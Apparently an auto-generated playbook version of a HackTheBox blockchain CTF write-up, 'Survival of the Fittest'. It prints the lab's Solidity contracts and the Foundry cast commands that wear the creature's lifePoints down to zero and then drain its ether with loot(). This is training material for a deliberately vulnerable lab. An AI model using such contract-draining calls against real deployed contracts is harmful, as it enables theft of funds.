# Survival of the Fittest

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-828645378A83B6E5`
> Repository: jon-brandy/hackthebox
> Original path: Categories/Blockchain/Survival of the Fittest/README.md
> Source: https://github.com/jon-brandy/hackthebox/blob/cb653705b9b2151d2446632c9c22f19e97d2ae29/Categories/Blockchain/Survival%20of%20the%20Fittest/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Alex had always dreamed of becoming a warrior, but she wasn't particularly skilled. When the opportunity arose to join a group of seasoned warriors on a quest to a mysterious island filled with real-life monsters, she hesitated. But the thought of facing down fearsome beasts and emerging victorious was too tempting to resist, and she reluctantly agreed to join the group. As they made their way through the dense, overgrown forests of the island, Alex kept her senses sharp, always alert for the slightest sign of danger. But as she crept through the underbrush, sword drawn and ready, she was startled by a sudden movement ahead of her. She froze, heart pounding in her chest as she realized that she was face to face with her first monster.

## Concept

Alex had always dreamed of becoming a warrior, but she wasn't particularly skilled. When the opportunity arose to join a group of seasoned warriors on a quest to a mysterious island filled with real-life monsters, she hesitated. But the thought of facing down fearsome beasts and emerging victorious was too tempting to resist, and she reluctantly agreed to join the group. As they made their way through the dense, overgrown forests of the island, Alex kept her senses sharp, always alert for the slightest sign of danger. But as she crept through the underbrush, sword drawn and ready, she was startled by a sudden movement ahead of her. She froze, heart pounding in her chest as she realized that she was face to face with her first monster.

## Objective

Reproduce the documented solution for Survival of the Fittest and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- STEPS:
- STEPS: (command 2)
- FLOW
- FLAG

## Phases

### analysis: STEPS:

1. In this challenge we're given 2 solidity codes. Creature.sol Setup.sol 2. After opened the web applications, it seems we need to beat the enemy which has lifeStock of 20 (written in the Creature.sol) code. 3. Anyway you can solve this challenge by reading the guideline page by clicking the docs option at the navbar. 4. So let's just go straight-forward.

Documented artifact:
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

contract Creature {
    
    uint256 public lifePoints;
    address public aggro;

    constructor() payable {
        lifePoints = 20;
    }

    function strongAttack(uint256 _damage) external{
        _dealDamage(_damage);
    }
    
    function punch() external {
        _dealDamage(1);
    }

    function loot() external {
        require(lifePoints == 0, "Creature is still alive!");
        payable(msg.sender).transfer(address(this).balance);
    }

    function _dealDamage(uint256 _damage) internal {
        aggro = msg.sender;
        lifePoints -= _damage;
    }
}

### analysis: STEPS: (command 2)

1. In this challenge we're given 2 solidity codes. Creature.sol Setup.sol 2. After opened the web applications, it seems we need to beat the enemy which has lifeStock of 20 (written in the Creature.sol) code. 3. Anyway you can solve this challenge by reading the guideline page by clicking the docs option at the navbar. 4. So let's just go straight-forward.

```sol
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Creature} from "./Creature.sol";

contract Setup {
    Creature public immutable TARGET;

    constructor() payable {
        require(msg.value == 1 ether);
        TARGET = new <REDACTED_FLAG>();
    }
    
    function isSolved() public view returns (bool) {
        return address(TARGET).balance == 0;
    }
}
```

### analysis: FLOW

5. We just need to use the private key address (because we will use cast send) and the target address. BEATING THE ENEMY CHECKING THE LIFEPOINTS 6. Great we beat them. 7. Let's loot the flag! LOOT THE FLAG 8. Now let's open the /flag endpoint. RESULT 9. Got the flag!

```bash
/rpc is our endpoint for the attack --> either using strongAttack() or punch().
Then we can check the enemy lifepoint simply by cast call lifePoints()
Next after we killed the enemy, we cast send loot().
And just access /flag to grab our flag.
```

**Expected:** We need to do cast send strongAttack() function or we can just do it again and again by cast call punch() function.
When the lifePoints of creature is 0, then we do cast send loot() to get the flag.
Then we can open the flag at the /flag endpoint.
...
cast send --rpc-url http://ip:port/rpc --private-key private_key_address target_address "strongAttack(dataType)" value
...
cast call --rpc-url ip:port/rpc target_address "lifePoints()"
...
cast send --rpc-url http://ip:port/rpc --private-key private_key_address target_address "loot()"

### flag_recovery: FLAG

Perform the documented FLAG step.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `jon-brandy/hackthebox`
- Path: `Categories/Blockchain/Survival of the Fittest/README.md`
- Commit: `cb653705b9b2151d2446632c9c22f19e97d2ae29`
- URL: https://github.com/jon-brandy/hackthebox/blob/cb653705b9b2151d2446632c9c22f19e97d2ae29/Categories/Blockchain/Survival%20of%20the%20Fittest/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
